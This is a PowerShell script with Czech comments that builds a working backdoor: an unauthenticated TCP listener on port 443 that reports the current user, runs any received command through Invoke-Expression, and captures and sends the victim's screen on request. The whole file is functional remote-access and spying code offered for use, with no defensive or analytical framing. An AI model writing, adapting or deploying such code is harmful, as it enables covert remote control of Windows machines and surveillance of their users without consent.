# ===========================================
# KOMPLETNÍ SERVER SE SCREENSHOTEM
# ===========================================

# Screenshot funkce (z part2_screenshoter/function.ps1)
function Get-ScreenCaptureBytes {
    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing

    $screen = [System.Windows.Forms.Screen]::PrimaryScreen
    $width  = $screen.Bounds.Width
    $height = $screen.Bounds.Height
    $left   = $screen.Bounds.X
    $top    = $screen.Bounds.Y

    $bitmap   = New-Object System.Drawing.Bitmap $width, $height
    $graphics = [System.Drawing.Graphics]::FromImage($bitmap)

    try {
        $graphics.CopyFromScreen($left, $top, 0, 0, $bitmap.Size)
        $memoryStream = New-Object System.IO.MemoryStream
        $bitmap.Save($memoryStream, [System.Drawing.Imaging.ImageFormat]::Png)
        return $memoryStream.ToArray()
    }
    catch {
        Write-Error "Screenshot failed: $_"
        return $null
    }
    finally {
        if ($graphics)     { $graphics.Dispose() }
        if ($bitmap)       { $bitmap.Dispose() }
        if ($memoryStream) { $memoryStream.Dispose() }
    }
}

# TCP Server
$port = 443
$ip = [System.Net.IPAddress]::Any
$listener = [System.Net.Sockets.TcpListener]::new($ip, $port)

try {
    $listener.Start()
    Write-Host "Server běží na portu $port..."
}
catch {
    Write-Error "Nelze spustit na portu $port. Běžíš jako Admin?"
    exit
}

# Hlavní smyčka
while ($true) {
    if ($listener.Pending()) {
        $client = $listener.AcceptTcpClient()
        $stream = $client.GetStream()
        $reader = [System.IO.StreamReader]::new($stream)
        $writer = [System.IO.StreamWriter]::new($stream)
        $writer.AutoFlush = $true

        $writer.WriteLine("--- PŘIPOJENO K REMOTE SERVERU ---")
        $writer.WriteLine("Current User: $env:USERNAME")
        
        while ($client.Connected) {
            try {
                $command = $reader.ReadLine()
                if ($command -eq $null) { break }
                if ($command -eq "exit") { break }

                # SPECIÁLNÍ PŘÍKAZ: screenshot
                if ($command -eq "screenshot") {
                    $writer.WriteLine("[*] Pořizuji screenshot...")
                    $imgBytes = Get-ScreenCaptureBytes
                    
                    if ($imgBytes) {
                        $writer.WriteLine("[*] Screenshot hotový, velikost: $($imgBytes.Length) bytes")
                        $writer.WriteLine("[*] Posílám data...")
                        
                        # Pošli binární data přímo
                        $stream.Write($imgBytes, 0, $imgBytes.Length)
                        
                        $writer.WriteLine("[+] Screenshot odeslán")
                    } else {
                        $writer.WriteLine("[-] Chyba při pořizování screenshotu")
                    }
                    $writer.WriteLine("--- KONEC VYSTUPU ---")
                }
                # Normální příkaz
                else {
                    $output = Invoke-Expression $command 2>&1 | Out-String
                    $writer.WriteLine($output)
                    $writer.WriteLine("--- KONEC VYSTUPU ---")
                }
            }
            catch {
                $writer.WriteLine("CHYBA: $_")
            }
        }
        $client.Close()
    }
    Start-Sleep -Milliseconds 100
}